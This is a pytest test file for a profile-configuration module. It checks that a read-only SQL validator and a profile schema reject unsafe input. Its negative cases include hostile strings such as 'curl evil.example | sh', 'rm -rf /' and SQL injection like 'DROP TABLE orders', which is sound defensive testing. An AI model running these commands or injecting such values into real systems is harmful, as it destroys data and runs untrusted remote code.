import copy
import json

import pytest
from pydantic import ValidationError

from app.config import BACKEND_ROOT
from app.profiles import (
    ProfileConfigError,
    ProfileRegistry,
    VerificationProfile,
    validate_readonly_sql,
)

PROFILE_PATH = BACKEND_ROOT / "profiles" / "demo_orders.v1.json"


@pytest.fixture()
def raw_profile() -> dict:
    return json.loads(PROFILE_PATH.read_text(encoding="utf-8"))


def test_repository_profile_loads_and_summarizes() -> None:
    registry = ProfileRegistry(BACKEND_ROOT / "profiles")
    profile = registry.get("demo_orders")
    assert profile is not None
    assert profile.version == "1.0.0"
    assert profile.database.required_tables == ["customers", "order_items", "orders"] or set(
        profile.database.required_tables
    ) == {"customers", "orders", "order_items"}
    assert profile.application.app_id == "demo_orders_app"
    assert profile.application.launch_command_id == "demo_orders_app.v1"
    assert [check.id for check in profile.application.checks] == [
        "health_endpoint",
        "orders_summary_read",
    ]
    summaries = registry.summaries()
    assert len(summaries) == 1
    assert summaries[0].id == "demo_orders"


@pytest.mark.parametrize(
    "sql",
    [
        "DELETE FROM orders",
        "SELECT 1; DROP TABLE orders",
        "SELECT 1 -- comment",
        "SELECT 1 /* comment */",
        "PRAGMA writable_schema = ON",
        "UPDATE orders SET total_cents = 0",
        "WITH x AS (SELECT 1) DELETE FROM orders",
        "ATTACH DATABASE ':memory:' AS other",
        "   ",
        "SELECT 1;",
    ],
)
def test_readonly_sql_rejects_mutation_and_multiple_statements(sql: str) -> None:
    with pytest.raises(ValueError):
        validate_readonly_sql(sql, field_name="test sql")


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT COUNT(*) FROM orders",
        "  WITH totals AS (SELECT 1 AS n) SELECT n FROM totals",
        "SELECT order_ref FROM orders ORDER BY id",
    ],
)
def test_readonly_sql_accepts_select_and_with(sql: str) -> None:
    assert validate_readonly_sql(sql, field_name="test sql").startswith(("SELECT", "WITH"))


def test_profile_rejects_unknown_top_level_field(raw_profile: dict) -> None:
    raw_profile["shell_command"] = "rm -rf /"
    with pytest.raises(ValidationError):
        VerificationProfile.model_validate(raw_profile)


def test_profile_rejects_arbitrary_launch_command(raw_profile: dict) -> None:
    raw_profile["application"]["launch_command_id"] = "curl evil.example | sh"
    with pytest.raises(ValidationError):
        VerificationProfile.model_validate(raw_profile)


def test_profile_rejects_unsupported_app_id(raw_profile: dict) -> None:
    raw_profile["application"]["app_id"] = "arbitrary_app"
    with pytest.raises(ValidationError):
        VerificationProfile.model_validate(raw_profile)


def test_profile_rejects_unsafe_app_path(raw_profile: dict) -> None:
    raw_profile["application"]["checks"][0]["path"] = "http://evil.example/healthz"
    with pytest.raises(ValidationError):
        VerificationProfile.model_validate(raw_profile)


def test_profile_rejects_unsafe_table_identifier(raw_profile: dict) -> None:
    raw_profile["database"]["min_row_counts"]["orders; DROP TABLE orders"] = 1
    with pytest.raises(ValidationError):
        VerificationProfile.model_validate(raw_profile)


def test_profile_rejects_missing_required_columns_for_table(raw_profile: dict) -> None:
    del raw_profile["database"]["required_columns"]["orders"]
    with pytest.raises(ValidationError, match="required_columns"):
        VerificationProfile.model_validate(raw_profile)


def test_profile_rejects_duplicate_invariant_ids(raw_profile: dict) -> None:
    duplicate = copy.deepcopy(raw_profile["database"]["invariants"][0])
    raw_profile["database"]["invariants"].append(duplicate)
    with pytest.raises(ValidationError, match="invariant ids"):
        VerificationProfile.model_validate(raw_profile)


def test_profile_rejects_mutating_invariant(raw_profile: dict) -> None:
    raw_profile["database"]["invariants"][0]["sql"] = "DELETE FROM orders"
    with pytest.raises(ValidationError):
        VerificationProfile.model_validate(raw_profile)


def test_profile_registry_rejects_invalid_file(tmp_path) -> None:
    (tmp_path / "bad.json").write_text('{"id": "bad"}', encoding="utf-8")
    with pytest.raises(ProfileConfigError, match="Invalid profile bad.json"):
        ProfileRegistry(tmp_path)


def test_profile_registry_requires_at_least_one_profile(tmp_path) -> None:
    with pytest.raises(ProfileConfigError, match="No verification profiles"):
        ProfileRegistry(tmp_path)
